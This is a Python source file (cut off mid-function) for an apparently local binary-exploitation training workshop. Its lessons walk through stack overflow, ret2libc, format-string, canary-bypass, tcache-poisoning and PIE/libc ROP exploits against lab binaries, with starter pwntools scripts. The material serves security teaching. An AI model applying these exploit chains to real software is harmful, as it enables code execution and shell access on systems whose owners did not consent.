#!/usr/bin/env python3
"""Interactive, local solve-script workshop for Pwnology."""

import argparse
import cmd
import difflib
import json
import os
import re
import subprocess
import sys
import tempfile
from dataclasses import dataclass
from pathlib import Path
from textwrap import dedent

ROOT = Path(__file__).resolve().parent
_work_setting = Path(os.environ.get("PWNOLOGY_WORK", "work")).expanduser()
WORK = _work_setting if _work_setting.is_absolute() else ROOT / _work_setting
PROGRESS = WORK / "progress.json"
SOLVER_TIMEOUT = 15


@dataclass(frozen=True)
class GuideStep:
    title: str
    body: str


@dataclass(frozen=True)
class Lesson:
    name: str
    title: str
    binary: str
    marker: str
    document: str
    task: str
    capability: str
    proof: str
    inspection: str
    hints: tuple[str, ...]
    steps: tuple[GuideStep, ...]
    starter: str


TAGLINE = "Write the exploit. Then explain every qword."
STATUS_COLORS = {
    "FAIL": "31", "HINT": "36", "INFO": "36", "MAP": "36",
    "NEXT": "36", "PASS": "32", "PROOF": "32", "RUN": "36",
    "SAVE": "36", "STEP": "36", "UNLOCK": "33", "REPLAY": "33",
}


def accent(text: str, code: str = "1") -> str:
    """Emphasize only an interactive stream; captured output stays plain."""
    if "NO_COLOR" not in os.environ and sys.stdout.isatty():
        return f"\033[{code}m{text}\033[0m"
    return text


def banner() -> str:
    """ASCII masthead: an emblem box beside the wordmark, then a rule.

    Inspired by Bedrock Linux's logo banner. The rising blocks are an
    overflow motif. Unicode and color only on an interactive stream;
    piped or NO_COLOR output falls back to plain ASCII.
    """
    tty = "NO_COLOR" not in os.environ and sys.stdout.isatty()
    if tty:
        box = ["╭───────╮", "│  <*>  │", "│ ▂▄▆█▏ │", "╰───────╯"]
        dash = "─"
    else:
        box = ["+-------+", "| <*>   |", "| .-=#  |", "+-------+"]
        dash = "-"
    name = accent("pwn", "1") + accent("ology", "36")
    right = ["", name, accent("binary exploitation workshop", "2"), accent(TAGLINE, "2")]
    lines = [f"{accent(box[i], '2')}  {right[i]}".rstrip() for i in range(4)]
    lines.append(accent(dash * 48, "2"))
    return "\n".join(lines)


def status(label: str, message: str) -> None:
    print(f"{accent(f'[{label}]', STATUS_COLORS.get(label, '1'))} {message}")


def progress_bar(completed: int, width: int = 18) -> str:
    filled = completed * width // len(LESSONS)
    if "NO_COLOR" not in os.environ and sys.stdout.isatty():
        return accent("▰" * filled, "32") + accent("▱" * (width - filled), "2")
    return "[" + "#" * filled + "-" * (width - filled) + "]"


def starter(body: str) -> str:
    return dedent(body).lstrip()


def guide_step(title: str, body: str) -> GuideStep:
    return GuideStep(title, dedent(body).strip())


LESSONS = [
    Lesson(
        "ret2win", "Control saved RIP", "ret2win", "RET2WIN_OK",
        "docs/02-stack.md#21-ret2win-control-saved-rip",
        "Redirect vuln's saved return address to win. Keep SysV stack alignment in mind.",
        "saved-RIP control",
        "The overflow replaced saved RIP; an alignment ret entered win, and win emitted the marker.",
        "Break at vuln's ret in pwndbg and run x/4gx $rsp; compare the alignment gadget and win address with the payload.",
        ("Disassemble vuln and count bytes from buf to saved RIP.",
         "ROP(elf).find_gadget(['ret']) gives an alignment gadget; elf.sym.win is the destination."),
        (
            guide_step("Inspect the target before writing an exploit", '''
                Build the target if needed, then identify its architecture and mitigations:
                  make -C labs bin/ret2win
                  file labs/bin/ret2win
                  pwn checksec labs/bin/ret2win
                Run printf 'hello\\n' | labs/bin/ret2win and observe the prompt and normal exit.
                There is no success marker yet: RET2WIN_OK is printed only by the win function.
                This first inspection establishes what the program does before you change its control flow.
            '''),
            guide_step("Disassemble vuln and win", '''
                Run objdump -d -Mintel labs/bin/ret2win and find vuln and win. In gdb or
                pwndbg, disassemble vuln and disassemble win are convenient equivalents.
                Identify the 32-byte buf allocation, the read(..., buf, 0x100) overflow, and
                the saved RBP between buf and the saved return address. The saved-RIP offset
                is therefore 32 + 8 = 40 bytes. Locate the ret in vuln where control is taken.
            '''),
            guide_step("Create a script and resolve addresses", '''
                Run start ret2win, then open the displayed work/ret2win/solve.py. The starter
                loads PWN_LAB_BINARY and starts the real target. Inspect symbols with
                nm labs/bin/ret2win | grep ' win$'. In pwntools, elf.sym.win resolves that
                destination and ROP(elf).find_gadget(["ret"]) finds a single-ret gadget.
                A non-PIE executable keeps these executable addresses fixed between runs.
            '''),
            guide_step("Construct the first payload", '''
                Change offset from 0 to 40. Keep the existing payload structure:
                  flat(b"A" * offset, ret, elf.sym.win)
                The padding reaches saved RIP, the extra ret restores SysV stack alignment,
                and win is the next return destination. flat packs integers in the byte order
                selected by context.binary, so do not manually reverse the addresses.
            '''),
            guide_step("Debug the control transfer", '''
                Run check ret2win. If it crashes, set context.log_level = "debug" temporarily
                and inspect the exact bytes sent. In pwndbg, break at vuln's ret and inspect the
                stack with x/4gx $rsp. The first word should be the ret gadget and the next win.
                A crash inside a called function rather than at the first ret often means the
                offset is right but stack alignment is wrong. Change one assumption at a time.
            '''),
            guide_step("Validate and explain the first success", '''
                Run check ret2win until the real target prints RET2WIN_OK and exits successfully.
                On success, read overflowed buf, replaced saved RIP with the alignment gadget,
                and that gadget returned into win. win itself printed the marker; your script did
                not invent it. This is the core ret2win chain that later lessons extend with leaks,
                preserved canaries, and libc gadgets. Use next when you are ready to move on.
            '''),
        ),
        starter('''
            import os
            from pwn import *

            context.binary = elf = ELF(os.environ["PWN_LAB_BINARY"], checksec=False)
            io = process(elf.path)

            offset = 0  # Replace this with the measured saved-RIP offset.
            ret = ROP(elf).find_gadget(["ret"]).address
            payload = flat(b"A" * offset, ret, elf.sym.win)
            io.sendafter(b"Send your name:\\n", payload)
            print(io.recvall(timeout=2).decode("latin-1"), end="")
        '''),
    ),
    Lesson(
        "ret2libc", "Leak libc and call system", "ret2libc", "RET2LIBC_OK",
        "docs/02-stack.md#23-ret2libc-leak-rebase-call-system",
        "Leak puts@got with a ROP chain, re-enter vuln, then call system('/bin/sh') using the matching libc.",
        "two-stage libc ROP",
        "Stage 1 disclosed puts@got to rebase libc; stage 2 entered system('/bin/sh'), which executed the marker command.",
        "Log leaked_puts and both stage lengths, then inspect the stage-1 stack at vuln's ret before changing libc arithmetic.",
        ("Stage 1 is pop_rdi, puts@got, puts@plt, then a return to vuln; add ret gadgets for alignment.",
         "libc.address = leaked_puts - libc.sym.puts. Rebuild ROP(libc) after rebasing.",
         "The stage-2 chain ends with system, then a clean exit path. Send a shell command that prints the marker."),
        (
            guide_step("Build on ret2win and inspect the new target", '''
                Review the saved-RIP and alignment chain from ret2win. Build ret2libc, run
                pwn checksec labs/bin/ret2libc, and disassemble vuln. Its 64-byte buffer plus
                saved RBP makes the saved-RIP offset 72. Unlike ret2win, this executable has
                no win function or system import, so executable-only symbols are insufficient.
            '''),
            guide_step("Plan a two-stage information leak", '''
                Run start ret2libc. Inspect elf.plt.puts, elf.got.puts, and the executable's
                pop rdi ; ret and ret gadgets. Stage 1 must call puts(puts@got), then return to
                vuln for a second overflow. The GOT entry contains the resolved libc address;
                the PLT stub performs the call. Reuse ret2win's alignment ret before puts and
                before re-entering vuln.
            '''),
            guide_step("Construct stage 1 and parse the leak", '''
                Replace stage1 with padding, pop_rdi, elf.got.puts, ret, elf.plt.puts, ret,
                and elf.sym.vuln. After sendafter, read one line with io.recvline().rstrip(b"\\n").
                Convert up to eight leaked bytes with u64(leak_line[:8].ljust(8, b"\\0")). A NUL
                in the address can make the line shorter than eight bytes; padding restores u64's
                required width. Log the value so a failed run still shows what was parsed.
            '''),
            guide_step("Rebase the matching libc", '''
                The checker supplies PWN_LAB_LIBC for the target's actual runtime libc, and the
                starter already loads it. Before changing libc.address, libc.sym.puts is the
                symbol's offset. Set libc.address = leaked_puts - libc.sym.puts. Afterwards,
                next(libc.search(b"/bin/sh\\0")) and ROP(libc) yield runtime addresses. Rebuild
                ROP(libc) only after rebasing; stale gadget addresses belong to the old base.
            '''),
            guide_step("Construct the system stage", '''
                Build stage2 from 72 padding bytes, libc's pop rdi ; ret, the /bin/sh address,
                an alignment ret, libc.sym.system, another ret, and libc.sym.exit. The exit path
                prevents system returning into uncontrolled data. The starter's following
                io.sendline asks the spawned shell to echo the target-visible marker and exit.
            '''),
            guide_step("Debug each stage independently", '''
                A stage-1 crash means checking the offset, gadgets, or alignment before touching
                libc arithmetic. An implausible libc base means checking which line was parsed
                and whether PWN_LAB_LIBC matches the process. A stage-2 crash means checking that
                all gadgets and symbols were resolved after rebasing. Use context.log_level =
                "debug" and pwndbg breakpoints at vuln's ret to compare the chain with $rsp.
            '''),
            guide_step("Validate the full chain", '''
                Run check ret2libc. Passing requires a zero solver exit and RET2LIBC_OK emitted
                through the shell started by system. Confirm both stages in your own notes: the
                first leak defeats libc ASLR, and the second uses that base without any hardcoded
                runtime address. Then use next to apply ROP reasoning to a format-string write.
            '''),
        ),
        starter('''
            import os
            from pwn import *

            context.binary = elf = ELF(os.environ["PWN_LAB_BINARY"], checksec=False)
            libc = ELF(os.environ["PWN_LAB_LIBC"], checksec=False)
            io = process(elf.path)
            offset = 72

            # Build and send stage 1: puts(puts@got), followed by vuln.
            stage1 = flat(b"A" * offset)
            io.sendafter(b"Stage input:\\n", stage1)

            # Parse the leak, set libc.address, and locate /bin/sh plus gadgets.
            leaked_puts = 0

            # Build and send stage 2: system('/bin/sh'), then exit cleanly.
            stage2 = flat(b"A" * offset)
            io.sendafter(b"Stage input:\\n", stage2)
            io.sendline(b"echo RET2LIBC_OK; exit")
            print(io.recvall(timeout=3).decode("latin-1"), end="")
        '''),
    ),
    Lesson(
        "format", "Turn a format string into a write", "format", "FORMAT_OK",
        "docs/03-format-string.md#33-from-leaks-to-a-write",
        "Use fmtstr_payload to change target to 0x1337 without overflowing the input buffer.",
        "positional format-string write",
        "Generated positional %hn writes changed target to 0x1337; the target comparison then emitted the marker.",
        "Print offset, len(payload), and payload.hex(); verify the positional index with a short %N$p probe and recheck elf.sym.target.",
        ("Find the positional index of the input buffer with a small %N$p probe.",
         "fmtstr_payload(offset, {elf.sym.target: 0x1337}, write_size='short') builds the write."),
        (
            guide_step("Inspect the format-string target", '''
                Build labs/bin/format if needed, check its mitigations, and disassemble main.
                Find the call that uses your input as a format string and the later comparison
                against 0x1337. Use nm labs/bin/format | grep ' target$' to locate the global.
                Run the target once with %p to distinguish a disclosure from the write you need.
            '''),
            guide_step("Measure the positional argument offset", '''
                Run start format. Probe the real target with a short input such as
                AAAA.%1$p.%2$p.%3$p.%4$p.%5$p.%6$p.%7$p.%8$p and identify where 0x41414141
                appears. That position is the offset passed to fmtstr_payload; it describes
                where variadic argument lookup reaches your buffered bytes, not a stack-RIP
                overwrite offset like ret2win's 40.
            '''),
            guide_step("Generate a targeted write", '''
                Set offset to the measured position and replace payload with
                fmtstr_payload(offset, {elf.sym.target: 0x1337}, write_size="short").
                The appended address and generated %hn directives perform the write. Let
                pwntools arrange the directives and padding rather than guessing print counts.
                Keep the starter's sendlineafter and output collection unchanged.
            '''),
            guide_step("Debug the write without overflowing", '''
                Assert or print len(payload) and keep it below the target's 128-byte input limit.
                If target does not change, verify the positional offset and elf.sym.target first.
                If the payload crashes the target, inspect its embedded addresses with
                payload.hex() and confirm no probe directives remain. Use context.log_level =
                "debug" to see exactly what is sent; a format leak alone is not success.
            '''),
            guide_step("Validate the arbitrary write", '''
                Run check format. The target compares the modified global and emits FORMAT_OK
                only when it contains 0x1337. Explain how positional arguments, printed-character
                counts, and %hn combine into the write. Use next when you can distinguish that
                primitive from the control-flow overwrite used in ret2win.
            '''),
        ),
        starter('''
            import os
            from pwn import *

            context.binary = elf = ELF(os.environ["PWN_LAB_BINARY"], checksec=False)
            io = process(elf.path)
            offset = 0  # Replace with the discovered positional format offset.

            payload = b"%p"  # Replace with a targeted write to elf.sym.target.
            io.sendlineafter(b"Enter a format string:\\n", payload)
            print(io.recvall(timeout=2).decode("latin-1"), end="")
        '''),
    ),
    Lesson(
        "canary", "Leak and preserve a stack canary", "canary", "CANARY_OK",
        "docs/03-format-string.md#38-using-a-format-leak-to-bypass-a-canary",
        "Leak the canary in stage 1, place it at the correct frame offset, and return to win in stage 2.",
        "canary-preserving ROP",
        "The format disclosure restored the original canary; the aligned overflow reached win without tripping the guard check.",
        "Log canary in hexadecimal and compare it with the active frame's guard in pwndbg immediately before vuln returns.",
        ("The supplied build exposes the canary at %11$p; verify it if your compiler differs.",
         "The overflow layout is 40 padding bytes, the 8-byte canary, saved RBP, then the ROP chain."),
        (
            guide_step("Inspect the canary and both input stages", '''
                Build and run pwn checksec labs/bin/canary, then disassemble vuln. Identify the
                canary load before read and the comparison before the function returns. Run the
                target and note the Leak stage followed by the Overflow stage. Unlike ret2win,
                overwriting saved RIP without restoring the canary deliberately stops the return.
            '''),
            guide_step("Disclose and parse the canary", '''
                Run start canary. The supplied build exposes the canary as positional value 11;
                verify with a small format probe if your build differs. The starter sends %11$p
                and parses one hexadecimal line. Log canary with f"{canary:#x}" and confirm it
                looks like a full pointer-sized value before constructing the overflow.
            '''),
            guide_step("Lay out the overflow", '''
                Extend the payload to flat(b"A" * 40, canary, b"B" * 8, ret, elf.sym.win),
                where ret is ROP(elf).find_gadget(["ret"]).address. The 40 bytes reach the
                canary, the leaked value restores it, B * 8 replaces saved RBP, and the aligned
                ret2win chain controls saved RIP. flat packs the integer canary little-endian
                under the target's context; reversing it again would corrupt the guard.
            '''),
            guide_step("Debug mitigation failures", '''
                A stack-smashing message means the leak position, canary placement, or byte order
                is wrong; do not respond by changing win's address. A crash after a correct canary
                check means inspecting saved-RIP alignment just as in ret2win. Use pwndbg to
                compare the leaked value with the canary in the active frame before vuln returns.
            '''),
            guide_step("Validate disclosure plus control flow", '''
                Run check canary. CANARY_OK must come from the target's win function after the
                canary comparison succeeds. Record the two primitives separately: format-string
                disclosure reveals the guard, and the overflow preserves it while reusing the
                aligned ret2win chain. Use next to move from stack metadata to heap metadata.
            '''),
        ),
        starter('''
            import os
            from pwn import *

            context.binary = elf = ELF(os.environ["PWN_LAB_BINARY"], checksec=False)
            io = process(elf.path)
            position = 11

            io.sendlineafter(b"Leak stage:\\n", f"%{position}$p".encode())
            canary = int(io.recvline().strip(), 16)

            # Preserve the canary and saved-RIP layout, then enter win aligned.
            payload = flat(b"A" * 40, canary)
            io.sendafter(b"Overflow stage:\\n", payload)
            print(io.recvall(timeout=2).decode("latin-1"), end="")
        '''),
    ),
    Lesson(
        "tcache", "Poison a safe-linked tcache list", "tcache", "TCACHE_OK",
        "docs/04-heap.md#46-runnable-safe-linking-tcache-poisoning",
        "Use the UAF to leak a safe-linking key, poison a freed chunk, and allocate over target. Menu helpers are provided.",
        "safe-linked tcache poisoning",
        "The UAF disclosed the safe-linking key; an encoded fd redirected allocations to target, whose 0xdeadbeef check emitted the marker.",
        "Log heap_key and encoded_target, then inspect the tcache head immediately after freeing B and before the next allocation.",
        ("A lone freed chunk stores fd == chunk_position >> 12.",
         "After freeing A then B, B's encoded next should be elf.sym.target ^ heap_key.",
         "Two following allocations return B and target. Write 0xdeadbeef, then choose menu option 5."),
        (
            guide_step("Inspect the allocator target and assumptions", '''
                Build labs/bin/tcache and read its menu by running it once. Check the binary's
                symbols and disassemble add, free, edit, and show if present. This lesson assumes
                the matching modern glibc's safe-linking and tcache behavior described in the heap
                chapter. Identify the UAF: show and edit can access an index after it is freed.
            '''),
            guide_step("Map chunks and the protection formula", '''
                Run start tcache and review the menu helpers. For a freed chunk at pos, glibc
                protects its next pointer as PROTECT_PTR(pos, next) = (pos >> 12) ^ next. A lone
                chunk has next = NULL, so its disclosed fd is pos >> 12. The lab's same-page A/B
                layout lets one leaked key protect B's replacement pointer as well.
            '''),
            guide_step("Leak the safe-linking key", '''
                Use add(0), free(0), then heap_key = u64(show(0)). Log it in hexadecimal. This is
                a heap-position key, not an absolute heap base. Reclaim A with add(0), allocate B
                with add(1), then free(0) and free(1). The tcache head is now B and its encoded
                next originally points to A. Keep this order visible in your script.
            '''),
            guide_step("Poison B and allocate over target", '''
                Set encoded_target = elf.sym.target ^ heap_key and use edit(1, p64(encoded_target))
                while B is freed. add(2) returns B and updates the head to target; add(3) then
                returns target. Finish with edit(3, p64(0xDEADBEEF)) and retain menu option 5.
                The poisoned pointer must be protected with B's key, not written as a raw address.
            '''),
            guide_step("Debug the heap sequence", '''
                If the key is zero or malformed, check that show reads a lone freed chunk before
                allocating B. If allocation crashes, verify free order, the same-page assumption,
                and the XOR formula. If the final value is wrong, use pwndbg to inspect tcache's
                head after each add and the global target after edit. Do not add random chunks:
                every allocation changes the list that the next step depends on.
            '''),
            guide_step("Validate the target-visible write", '''
                Run check tcache. The target must observe 0xdeadbeef in target and print TCACHE_OK.
                Explain the chain as disclosure, metadata forgery, two allocations, and a write;
                safe-linking changes the encoding but does not prevent the UAF. Use next for the
                capstone, which combines PIE and libc rebasing into one final ROP exercise.
            '''),
        ),
        starter('''
            import os
            from pwn import *

            context.binary = elf = ELF(os.environ["PWN_LAB_BINARY"], checksec=False)
            io = process(elf.path)

            def add(index, size=0x80):
                io.sendlineafter(b"choice: ", b"1")
                io.sendlineafter(b"index size: ", str(index).encode())
                io.sendline(str(size).encode())

            def free(index):
                io.sendlineafter(b"choice: ", b"2")
                io.sendlineafter(b"index: ", str(index).encode())

            def edit(index, data):
                io.sendlineafter(b"choice: ", b"3")
                io.sendlineafter(b"index length: ", str(index).encode())
                io.sendline(str(len(data)).encode())
                io.sendafter(b"raw data:\\n", data)

            def show(index):
                io.sendlineafter(b"choice: ", b"4")
                io.sendlineafter(b"index: ", str(index).encode())
                io.recvuntil(b"data:\\n")
                return io.recvn(8)

            # Build the A/B heap sequence, leak the key, and poison B's fd.
            heap_key = 0

            io.sendlineafter(b"choice: ", b"5")
            print(io.recvall(timeout=2).decode("latin-1"), end="")
        '''),
    ),
    Lesson(
        "capstone", "Rebase PIE and libc for a final ROP chain", "capstone", "CAPSTONE_OK",
        "docs/09-capstone.md",
        "Use banner and puts leaks to rebase a stripped PIE and libc, then build a libc ROP chain to system('/bin/sh').",
        "combined PIE and libc ROP",
        "Banner and puts disclosures rebased PIE and libc; the final libc ROP chain launched system('/bin/sh') to execute the marker command.",
        "Log leaked_banner, leaked_puts, pie_base, and libc.address; verify both computed bases are page-aligned before inspecting the ROP chain.",
        ("Find the unique banner's file/virtual address with next(elf.search(banner_bytes)); pie_base = leaked_banner - that RVA.",
         "Set libc.address = leaked_puts - libc.sym.puts before resolving libc gadgets or /bin/sh.",
         "Measure the overflow offset in the disassembly, account for saved RBP, and align system with a libc ret gadget."),
        (
            guide_step("Inspect the stripped PIE before exploiting it", '''
                Build labs/bin/capstone, run file and pwn checksec on it, then run it once. Confirm
                stripped PIE, NX, and full RELRO. Record the two initial disclosures: a unique
                embedded banner address in the main executable and a resolved libc puts address.
                nm no longer provides a convenient win symbol, so use objdump -d -Mintel and the
                leaks rather than assuming fixed function addresses.
            '''),
            guide_step("Parse both disclosures", '''
                Run start capstone. The starter compiles, loads PWN_LAB_BINARY and PWN_LAB_LIBC,
                and parses the banner and puts lines into integers. Add log.info statements and
                run the script to verify both values look like runtime pointers. Do not hardcode
                either value: ASLR makes a later run different, and the checker supplies a fresh
                process every time.
            '''),
            guide_step("Recover the PIE base from embedded bytes", '''
                Use strings -a labs/bin/capstone and disassembly to identify the unique banner
                bytes. In the script, search for b"pwnology-capstone-banner-7f3a\\0" with
                next(elf.search(...)); while elf.address is zero, the result is the banner's RVA.
                Compute pie_base = leaked_banner - banner_rva, require page alignment as a
                sanity check, then set elf.address = pie_base for further executable lookups.
            '''),
            guide_step("Rebase libc and measure the overflow", '''
                Compute libc.address = leaked_puts - libc.sym.puts before resolving any other libc
                symbols. Then locate next(libc.search(b"/bin/sh\\0")) and build ROP(libc).
                Disassemble the vulnerable input path to measure padding through saved RIP,
                including saved RBP where present. The banner leak gives PIE rebasing; it does not
                replace this layout analysis or reveal a prebuilt shell function.
            '''),
            guide_step("Construct the final libc ROP chain", '''
                Complete the starter's payload with padding, libc's pop rdi ; ret, /bin/sh, an
                alignment ret, libc.sym.system, and a clean libc.sym.exit path. All these runtime
                addresses must include libc.address. The following sendline asks the shell to
                print CAPSTONE_OK. Keep the target-visible marker command, but do not treat a
                locally printed string without a working shell as a solution.
            '''),
            guide_step("Debug rebasing and control flow separately", '''
                A non-page-aligned PIE or libc base means checking the leaked line and subtracted
                RVA/symbol offset. A crash before system means checking the overflow layout and
                gadget bases; a crash inside system often means alignment. Use context.log_level =
                "debug" and pwndbg to inspect $rsp at the vulnerable ret. Full RELRO and NX are why
                this solution reuses libc code instead of overwriting a GOT entry or injecting data
                as executable code.
            '''),
            guide_step("Validate the capstone", '''
                Run check capstone. Passing requires the real target to launch the shell, execute
                the marker command, and let the solver exit successfully. Your explanation should
                connect banner RVA subtraction, puts-based libc rebasing, and the final ROP chain.
                The completed lessons list and per-lesson attempts remain saved for later review.
            '''),
        ),
        starter('''
            import os
            import re
            from pwn import *

            context.binary = elf = ELF(os.environ["PWN_LAB_BINARY"], checksec=False)
            libc = ELF(os.environ["PWN_LAB_LIBC"], checksec=False)
            io = process(elf.path)

            def parse_leak(line):
                match = re.search(rb"0x[0-9a-fA-F]+", line)
                if match is None:
                    raise ValueError(f"could not parse pointer from {line!r}")
                return int(match.group(0), 16)

            leaked_banner = parse_leak(io.recvline())
            leaked_puts = parse_leak(io.recvline())

            # Find the banner RVA, then compute pie_base = leaked_banner - banner_rva.
            banner_rva = next(elf.search(b"pwnology-capstone-banner-7f3a\\0"))
            pie_base = 0

            # Rebase libc from puts, measure the saved-RIP offset, and build the ROP chain.
            libc.address = 0
            offset = 0
            payload = flat(b"A" * offset)
            # Fill the 0x200-byte read so it cannot consume the shell command.
            io.sendafter(b"Input:\\n", payload.ljust(0x200, b"\\0"))
            io.sendline(b"echo CAPSTONE_OK; exit")
            print(io.recvall(timeout=3).decode("latin-1"), end="")
        '''),
    ),
]

BY_NAME = {lesson.name: lesson for lesson in LESSONS}


def initial_progress(completed_names: list[str] | None = None) -> dict:
    done = sorted(set(completed_names or []))
    current = next((lesson.name for lesson in LESSONS if lesson.name not in done), LESSONS[0].name)
    return {
        "current": current,
        "lessons": {
            lesson.name: {"step": 1, "hints": 0, "attempts": 0}
            for lesson in LESSONS
        },
        "completed": done,
    }


def load_progress() -> dict:
    if not PROGRESS.exists():
        return initial_progress()
    data = json.loads(PROGRESS.read_text(encoding="utf-8"))
    done = sorted({name for name in data.get("completed", []) if name in BY_NAME})
    progress = initial_progress(done)
    current = data.get("current")
    if current in BY_NAME:
        progress["current"] = current
    saved_lessons = data.get("lessons", {})
    for lesson in LESSONS:
        saved = saved_lessons.get(lesson.name, {})
        state = progress["lessons"][lesson.name]
        state["step"] = min(max(int(saved.get("step", 1)), 1), len(lesson.steps))
        state["hints"] = min(max(int(saved.get("hints", 0)), 0), len(lesson.hints))
        state["attempts"] = max(int(saved.get("attempts", 0)), 0)
    return progress


def save_progress(progress: dict) -> None:
    WORK.mkdir(parents=True, exist_ok=True)
    temporary_name = None
    try:
        with tempfile.NamedTemporaryFile(
            mode="w", encoding="utf-8", dir=WORK,
            prefix=".progress.", suffix=".tmp", delete=False,
        ) as temporary:
            temporary_name = temporary.name
            json.dump(progress, temporary, indent=2)
            temporary.write("\n")
            temporary.flush()
            os.fsync(temporary.fileno())
        os.replace(temporary_name, PROGRESS)
    finally:
        if temporary_name is not None and os.path.exists(temporary_name):
            os.unlink(temporary_name)


def select_lesson(progress: dict, lesson: Lesson) -> dict:
    progress["current"] = lesson.name
    save_progress(progress)
    return progress["lessons"][lesson.name]


def current_lesson() -> Lesson:
    return BY_NAME[load_progress()["current"]]


def following_lesson(lesson: Lesson) -> Lesson | None:
    index = LESSONS.index(lesson)
    return LESSONS[index + 1] if index + 1 < len(LESSONS) else None


def next_goal(progress: dict) -> str:
    done = set(progress["completed"])
    current = BY_NAME[progress["current"]]
    if current.name not in done:
        return f"Prove {current.capability}: check {current.name} (requires {current.marker})."
    remaining = next((lesson for lesson in LESSONS if lesson.name not in done), None)
    if remaining:
        return f"Acquire {remaining.capability}: guide {remaining.name}."
    return "All six down. Replay any lesson with guide LESSON, or go find a real CTF."


def list_lessons() -> None:
    progress = load_progress()
    done = set(progress["completed"])
    current = BY_NAME[progress["current"]]
    position = LESSONS.index(current) + 1
    status(
        "MAP",
        f"Course {progress_bar(len(done))} {len(done)}/{len(LESSONS)} capabilities; "
        f"current {current.name} ({position}/{len(LESSONS)}).",
    )
    print(f"Next goal: {next_goal(progress)}")
    tty = "NO_COLOR" not in os.environ and sys.stdout.isatty()
    cursor = "▸" if tty else "*"
    print("\n" + accent("    STATUS  LESSON      STEP   HINTS  TRIES  CAPABILITY", "2"))
    for lesson in LESSONS:
        state = progress["lessons"][lesson.name]
        is_current = lesson.name == progress["current"]
        is_done = lesson.name in done
        lesson_status = "done" if is_done else "open"
        marker = accent(cursor, "36") if is_current else " "
        name = f"{lesson.name:10}"
        name = accent(name, "1") if is_current else name
        shown_status = accent(f"{lesson_status:7}", "32" if is_done else "2")
        step = f"{state['step']}/{len(lesson.steps)}"
        hints = f"{state['hints']}/{len(lesson.hints)}"
        print(
            f" {marker}  {shown_status}  {name}  {step:6}  {hints:5}  "
            f"{state['attempts']:5}  {lesson.capability}"
        )
    print("\n" + accent(f"{cursor} current lesson; resume it with 'guide'. Workspace: {WORK}", "2"))


def show_lesson(lesson: Lesson) -> None:
    progress = load_progress()
    state = select_lesson(progress, lesson)
    completed = lesson.name in progress["completed"]
    print(f"\n{lesson.title} ({lesson.name})")
    print("=" * (len(lesson.title) + len(lesson.name) + 3))
    print(f"Capability: {lesson.capability} ({'proven; replay available' if completed else 'not yet proven'})")
    print(f"Task: {lesson.task}")
    print(f"Guide: step {state['step']}/{len(lesson.steps)}; use 'guide {lesson.name}' to resume")
    print(f"Attempts: {state['attempts']}; hints revealed: {state['hints']}/{len(lesson.hints)}")
    print(f"Read: {ROOT / lesson.document.split('#')[0]}")
    print(f"Edit: {WORK / lesson.name / 'solve.py'}")
    print(f"Pass: the real exploit prints {lesson.marker}")


def guide_lesson(lesson: Lesson) -> None:
    progress = load_progress()
    state = select_lesson(progress, lesson)
    number = state["step"]
    step = lesson.steps[number - 1]
    status("STEP", f"{lesson.name} {number}/{len(lesson.steps)}: {step.title}")
    print(f"Capability: {lesson.capability}")
    print(step.body)
    print(f"\nEdit: {WORK / lesson.name / 'solve.py'}")
    print(f"Read: {ROOT / lesson.document.split('#')[0]} (the written chapter for this lesson)")
    if number < len(lesson.steps):
        print("Continue: step (or step NUMBER to jump; step back to review)")
    else:
        print(f"This is the final guided step. Validate with: check {lesson.name}")
    print(f"Hints: hint {lesson.name} reveals one; hint {lesson.name} --all reveals all.")
    status("SAVE", f"Checkpoint saved: {lesson.name}, step {number}/{len(lesson.steps)}.")


def change_step(argument: str = "") -> None:
    lesson = current_lesson()
    progress = load_progress()
    state = progress["lessons"][lesson.name]
    previous = state["step"]
    number = previous
    argument = argument.strip().lower()
    if not argument:
        number = min(number + 1, len(lesson.steps))
    elif argument == "back":
        number = max(number - 1, 1)
    else:
        try:
            requested = int(argument)
        except ValueError:
            status("FAIL", "Usage: step [NUMBER|back]")
            return
        if not 1 <= requested <= len(lesson.steps):
            status("FAIL", f"Choose a step from 1 to {len(lesson.steps)} for {lesson.name}.")
            return
        number = requested
    state["step"] = number
    select_lesson(progress, lesson)
    if number == previous and not argument:
        status("INFO", f"Already at the final guided step for {lesson.name}; run check {lesson.name} when ready.")
    guide_lesson(lesson)


def start_lesson(lesson: Lesson, force: bool = False) -> bool:
    progress = load_progress()
    select_lesson(progress, lesson)
    directory = WORK / lesson.name
    target = directory / "solve.py"
    existed = target.exists()
    if existed and not force:
        status("INFO", f"Keeping existing {target}; edit it directly. Use start --force to replace it.")
        status("SAVE", f"Current lesson saved as {lesson.name}; solve.py was not changed.")
        return False
    directory.mkdir(parents=True, exist_ok=True)
    target.write_text(lesson.starter, encoding="utf-8")
    target.chmod(0o755)
    status("SAVE", f"{'Replaced' if existed else 'Created'} {target}; current lesson is {lesson.name}.")
    show_lesson(lesson)
    return True


def next_lesson() -> Lesson:
    progress = load_progress()
    index = next(index for index, lesson in enumerate(LESSONS) if lesson.name == progress["current"])
    lesson = LESSONS[(index + 1) % len(LESSONS)]
    select_lesson(progress, lesson)
    status("NEXT", f"Selected {lesson.name}: {lesson.capability}.")
    if not (WORK / lesson.name / "solve.py").exists():
        start_lesson(lesson)
    else:
        show_lesson(lesson)
    return lesson


def local_libc(binary: Path) -> str:
    dependencies = subprocess.check_output(["ldd", str(binary)], text=True)
    match = re.search(r"=>\s+(\S*libc\.so\.6)\s", dependencies)
    if not match:
        raise RuntimeError("Could not locate libc with ldd")
    return match.group(1)


def print_solver_output(output: str) -> None:
    print("--- last solver output (up to 3000 characters) ---")
    print(output[-3000:].rstrip() or "(no output captured)")


def diagnose_failure(lesson: Lesson, returncode: int, output: str) -> tuple[str, str]:
    """Classify only evidence present in the exit status and captured output."""
    if re.search(r"stack smashing detected|__stack_chk_fail|canary (?:check )?(?:failed|mismatch|corrupt)", output, re.IGNORECASE):
        return (
            "Stack-smashing/canary failure",
            (
                "The captured output explicitly reports a stack-guard failure; "
                "the checker cannot infer which payload byte or earlier assumption caused it."
            ),
        )
    if re.search(
        r"invalid literal for (?:int|float)|could not convert string to (?:int|float)|"
        r"int\(\) argument must be|could not parse (?:pointer|leak)|"
        r"struct\.error:|unpack requires a buffer|binascii\.Error:",
        output,
        re.IGNORECASE,
    ):
        return (
            "Numeric/leak parsing failure",
            (
                "The solver output contains a numeric, pointer, or leak parsing exception. "
                "This identifies the failing operation, not the earlier exploit assumption that produced its input."
            ),
        )
    if returncode < 0 or re.search(
        r"\bEOF\b|Got EOF|EOFError|Segmentation fault|SIGSEGV|SIGABRT|SIGILL|SIGBUS|"
